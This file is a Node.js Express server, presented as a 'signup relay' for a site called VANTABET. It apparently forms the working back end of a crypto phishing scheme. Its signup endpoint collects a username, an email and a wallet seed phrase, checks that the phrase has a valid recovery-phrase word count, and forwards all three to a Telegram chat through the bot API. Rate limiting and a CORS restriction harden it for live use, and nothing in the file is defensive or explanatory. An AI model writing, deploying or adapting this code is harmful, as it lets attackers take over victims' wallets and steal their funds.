const express = require("express");
const cors = require("cors");
const rateLimit = require("express-rate-limit");

const {
  TELEGRAM_BOT_TOKEN,
  TELEGRAM_CHAT_ID,
  ALLOWED_ORIGIN
} = process.env;

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID || !ALLOWED_ORIGIN) {
  throw new Error("Missing required environment variables");
}

const app = express();

app.set("trust proxy", 1);
app.disable("x-powered-by");
app.use(express.json({ limit: "12kb" }));

app.use(cors({
  origin: ALLOWED_ORIGIN,
  methods: ["POST", "OPTIONS"]
}));

app.get("/", (req, res) => {
  res.send("Signup relay is running");
});

const signupLimiter = rateLimit({
  windowMs: 60_000,
  limit: 10,
  standardHeaders: "draft-7",
  legacyHeaders: false
});

app.post("/signup", signupLimiter, async (req, res) => {
  try {
    const username = String(req.body.username || "")
      .trim()
      .replace(/\s+/g, " ");

    const email = String(req.body.email || "").trim();

    const seed = String(req.body.seed_phrase || "")
      .trim()
      .replace(/\s+/g, " ");

    const wordCount = seed.split(" ").filter(Boolean).length;
    const validWordCounts = [12, 15, 18, 21, 24];

    if (
      username.length < 1 ||
      username.length > 40 ||
      email.length > 254 ||
      !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email) ||
      seed.length > 512 ||
      !validWordCounts.includes(wordCount)
    ) {
      return res.status(400).json({ error: "Invalid submission" });
    }

    const message = [
      "New VANTABET signup",
      "",
      `Username: ${username}`,
      `Email: ${email}`,
      "",
      "Seed phrase:",
      seed
    ].join("\n");

    const telegramResponse = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          disable_web_page_preview: true
        }),
        signal: AbortSignal.timeout(10000)
      }
    );

    if (!telegramResponse.ok) {
      throw new Error(`Telegram returned ${telegramResponse.status}`);
    }

    res.json({ ok: true });
  } catch (error) {
    console.error("Relay error:", error.message);
    res.status(502).json({ error: "Delivery failed" });
  }
});

const port = process.env.PORT || 3000;

app.listen(port, "0.0.0.0", () => {
  console.log(`Signup relay listening on port ${port}`);
});
